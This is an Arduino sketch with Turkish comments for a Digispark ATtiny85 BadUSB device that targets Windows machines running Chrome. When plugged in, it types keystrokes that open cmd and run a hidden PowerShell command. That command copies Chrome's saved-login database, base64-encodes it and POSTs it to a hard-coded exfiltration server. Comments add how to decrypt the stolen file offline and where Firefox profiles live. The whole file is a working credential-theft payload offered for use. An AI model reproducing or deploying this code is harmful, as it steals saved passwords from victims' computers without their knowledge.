/*
 * ============================================================
 *  win_chrome_creds.ino
 *  Kart : Digispark ATtiny85 (16.5 MHz) / Micronucleus
 *  Hedef: Windows 10 / 11 + Chrome (Default profil)
 *
 *  Akış: Win+R -> cmd ->
 *        "Login Data" (SQLite) -> %TEMP%\c.db
 *        ->  base64  ->  POST http://HOST/u/ID
 *
 *  NOT: Chrome v80+ kayıtları AES-GCM ile şifrelidir; çözme
 *       çevrimdışı yapılır (Local State anahtarı + DPAPI, oturum
 *       sahibinin kullanıcı hesabıyla). Bu script dosyayı sadece
 *       toplar; yerelde çözmez.
 *       Firefox istiyorsan yol: %APPDATA%\Mozilla\Firefox\Profiles\*
 * ============================================================
 */

#include <DigiKeyboard.h>
#include <avr/pgmspace.h>

/* ---------------- EXFIL SUNUCUSU ---------------- */
#define HOST "10.0.0.1:8080"
#define ID   "chrome01"

/* ---------------- AYARLAR ---------------- */
#define STARTUP_WAIT_MS 3000UL
#define KEY_DELAY_MS    10UL
#define PRE_WAIT_MS     900UL

const char CMD[] PROGMEM =
  "powershell -w h -ep b -c \"$p=Join-Path $env:LOCALAPPDATA "
  "'Google\\Chrome\\User Data\\Default\\Login Data';"
  "Copy-Item $p $env:TEMP\\c.db -Force;"
  "$b=[Convert]::ToBase64String([IO.File]::ReadAllBytes($env:TEMP+'\\c.db'));"
  "iwr http://" HOST "/u/" ID " -Method POST -Body $b\"";

static void typeP(const char *s) {
  char c;
  while ((c = (char)pgm_read_byte(s++))) {
    DigiKeyboard.print(c);
    DigiKeyboard.delay(KEY_DELAY_MS);
  }
}

static void typeStr(const char *s) {
  while (*s) {
    DigiKeyboard.print(*s++);
    DigiKeyboard.delay(KEY_DELAY_MS);
  }
}

void setup() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(STARTUP_WAIT_MS);

  DigiKeyboard.sendKeyStroke('r', MOD_GUI_LEFT);
  DigiKeyboard.delay(PRE_WAIT_MS);
  typeStr("cmd");
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1500);

  typeP(CMD);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
  DigiKeyboard.delay(1000);
}
